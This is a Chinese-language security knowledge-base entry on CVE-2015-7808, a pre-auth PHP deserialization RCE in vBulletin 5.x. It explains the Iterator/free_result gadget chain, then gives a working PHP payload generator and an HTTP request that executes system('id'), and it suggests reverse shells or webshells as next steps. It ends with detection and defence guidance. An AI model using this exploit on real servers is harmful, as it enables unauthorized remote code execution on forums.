---
id: web-php-deserialization-vbulletin-decodearguments-iterator-free-result-system
title: vBulletin 5.x 前台 RCE：ajax/api/hook/decodeArguments 反序列化 + Iterator rewind 触发 free_result 动态函数调用（CVE-2015-7808）
type: scenario
domain: web
path: web/php/deserialization
technique: php-unserialize-iterator-rewind-dynamic-callable
tags:
- vbulletin
- php
- deserialization
- pop-chain
- iterator
- rewind
- rce
- pre-auth
- cve-2015-7808
cve:
- CVE-2015-7808
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1257
  verified_at: '2026-12-14T15:40:48+08:00'
  notes: 已对照原文核对：routestring=ajax/api/hook/decodeArguments 经 handleAjaxApi/callApi/callNamed 反射进入 vB_Api_Hook::decodeArguments，@unserialize 后 foreach 触发 vB_dB_Result::rewind → vB_Database::free_result 动态调用 system，EXP 结构与原文一致，Burp 响应出现 uid=33(www-data) 回显；CVE-2015-7808 与原文标题一致；原文仅给出测试环境 vBulletin 5.1.4、未明确受影响版本区间，故未设 affected_versions；未执行原文 PoC。
url: /docs/web/php/deserialization/web-php-deserialization-vbulletin-decodearguments-iterator-free-result-system/
draft: false
kb_aliases:
- vBulletin 5 前台 RCE
- decodeArguments 反序列化
- vB_dB_Result rewind
- vB_Database free_result 动态调用
- CVE-2015-7808
- vBulletin ajax api 反序列化
---

# 一句话结论

vBulletin 5.x 的前台 ajax 路由 `ajax/api/hook/decodeArguments` 会把 `arguments` 参数直接 `unserialize`，随后 `foreach` 迭代该对象；构造实现了 `Iterator` 的 `vB_dB_Result`（`db` 指向 `vB_Database_MySQLi`、`recordset` 为命令），迭代触发的 `rewind()` 会调用 `db->free_result(recordset)`，而 `vB_Database::free_result` 按可控的 `$functions['free_result']` 动态调用任意函数，从而未授权执行 `system`/`assert` 等实现前台 RCE。

# 原理

- **前台路由可达**：`index.php` 对 `routestring` 以 `ajax/api` 开头的快速路由走 `vB5_Frontend_ApplicationLight`；`execute()` 依据 `routestring` 调用 `handleAjaxApi()`。`routestring=ajax/api/hook/decodeArguments` 被 `explode('/')` 后得到 controller=`hook`、method=`decodeArguments`，经 `Api_Interface_Collapsed::callApi` → `vB_Api::instance('hook')->callNamed('decodeArguments', $params)` → `ReflectionMethod::invokeArgs` 把用户参数原样传入 `vB_Api_Hook::decodeArguments`。
- **反序列化入口**：`vB_Api_Hook::decodeArguments($arguments)` 第一行执行 `@unserialize($arguments)`，攻击者可实例化任意已加载类并控制其属性（`__wakeup`/`__destruct` 不是必需，入口本身就是 unserialize）。
- **Iterator 迭代触发 rewind**：`decodeArguments` 随后 `foreach ($args as $varname => $value)` 遍历反序列化结果。PHP 在 `foreach` 一个实现了 `Iterator` 接口的对象时，会先调用其 `rewind()` 方法——这是本条链的关键触发器。
- **gadget 链**：`vB_dB_Result implements Iterator`，其 `rewind()` 中 `if ($this->recordset) { $this->db->free_result($this->recordset); }`；`$db` 与 `$recordset` 都是可在序列化中控制的 protected 属性（序列化名 `\0*\0db`、`\0*\0recordset`）。`$db` 选抽象类 `vB_Database` 的继承类 `vB_Database_MySQLi`（或 `vB_Database_MySQL`），其继承的 `vB_Database::free_result($queryresult)` 实现为 `return $this->functions['free_result']($queryresult);`——函数名与参数均可控，等价于任意函数调用。
- **执行效果**：`functions['free_result']='system'`、`recordset='id'` 时执行 `system('id')`，命令输出直接进入响应；换成 `assert` + `phpinfo()` 在 PHP 5 下同样可执行（assert 会求值字符串），因此 public EXP 用 assert 验证、最终 EXP 用 system 落地。
- **成立前提**：目标为存在该 ajax api 路由的 vBulletin 5.x，PHP 版本允许动态调用目标函数（原文复现环境 PHP 5.6.40）；无需登录（前台）。

# 触发条件

- 目标运行 vBulletin 5.x 且 `ajax/api/hook/decodeArguments` 路由可达（前台、无需认证）。
- 应用运行在 PHP 5.x 等允许 `system`/`assert` 等动态函数调用语义的环境（PHP 7+ 下 assert 字符串不再求值，但 system/exec 等仍可用）。
- 无 WAF/disable_functions 拦截序列化对象或危险函数。

# 利用步骤

1. 用 PHP 生成 payload：实例化 `vB_dB_Result(db=vB_Database_MySQLi('system'), recordset='id')` 并 `urlencode(serialize(...))`。
2. 请求论坛根目录下的 `/ajax/api/hook/decodeArguments?arguments=<urlencode 后的序列化串>`（GET/POST 均可，参数来自 `$_REQUEST`）。
3. 服务端 `unserialize` → `foreach` 触发 `vB_dB_Result::rewind` → `vB_Database_MySQLi::free_result('id')` → `system('id')`；响应中可见命令回显（原文响应出现 `uid=33(www-data) gid=33(www-data) groups=33(www-data)`，并伴随数据库错误 JSON）。
4. 将 `system` 替换为 `exec`/`passthru`/`shell_exec` 或把命令改为反弹 shell/写 webshell 完成进一步利用。

# PoC

```php
<?php
class vB_Database_MySQLi
{
    var $functions = array();
    public function __construct($fn = '')
    {
        $this->functions['free_result'] = $fn;   // 动态调用的函数名
    }
}
class vB_dB_Result
{
    protected $db = false;
    protected $recordset = false;
    public function __construct($db = '', $recordset = '')
    {
        $this->db = $db;
        $this->recordset = $recordset;           // 动态调用的参数
    }
}
echo urlencode(serialize(new vB_dB_Result(new vB_Database_MySQLi('system'), 'id')));
```

```http
GET /ajax/api/hook/decodeArguments?arguments=<上一步输出> HTTP/1.1
Host: target
Connection: close
```

说明：原文公开 EXP 使用 `vB_Database_MySQL` + `assert` + `phpinfo()` 验证（PHP 5 下 assert 会求值字符串），最终 EXP 使用 `vB_Database_MySQLi` + `system` + `id`；两种子类名均继承 `vB_Database`。

# 变体与关联

- 变体：`functions['free_result']` 可换成任意函数名（`system`/`exec`/`passthru`/`shell_exec`），参数即 `recordset`，可写文件、反弹 shell。
- 变体：同一 `foreach` 迭代模式可换用其他实现 `Iterator` 且 `rewind` 中做危险调用的类，gadget 不唯一。
- 关联：同类 vBulletin 5.x 前台 `ajax/api` 路由漏洞（如 CVE-2019-16759）攻击面相同但利用点不同。
- 关联：PHP 反序列化通用触发面——`unserialize` 后对结果做 `foreach`/`count`/字符串操作会触发 `Iterator::rewind`、`Countable::count`、`__toString` 等魔术方法，审计时需把“unserialize 的下游操作”纳入 gadget 搜索。
- 关联：[[web-php-deserialization-call-variable-class-method-reflection-invokeargs]]（可控属性经反射调用任意方法的通用链）。

# 检测与防御

- 升级到厂商修复版本；无法升级时移除/限制 `ajax/api/hook/decodeArguments` 等不必要的前台 ajax api 路由。
- 不对用户输入使用 `unserialize`：改用 `json_decode`；必须反序列化时使用 PHP 7+ 的 `allowed_classes` 白名单。
- `disable_functions` 禁用 `system/exec/passthru/shell_exec/assert` 等；PHP-FPM/容器以最小权限运行，限制出网。
- 检测：请求参数出现 URL 编码的 PHP 序列化对象（`O%3A<数字>%3A%22`、`%00%2A%00` 属性分隔符）访问 `decodeArguments`；响应中出现命令输出或数据库错误伴随异常对象参数；WAF 对 `arguments` 参数做序列化特征拦截。
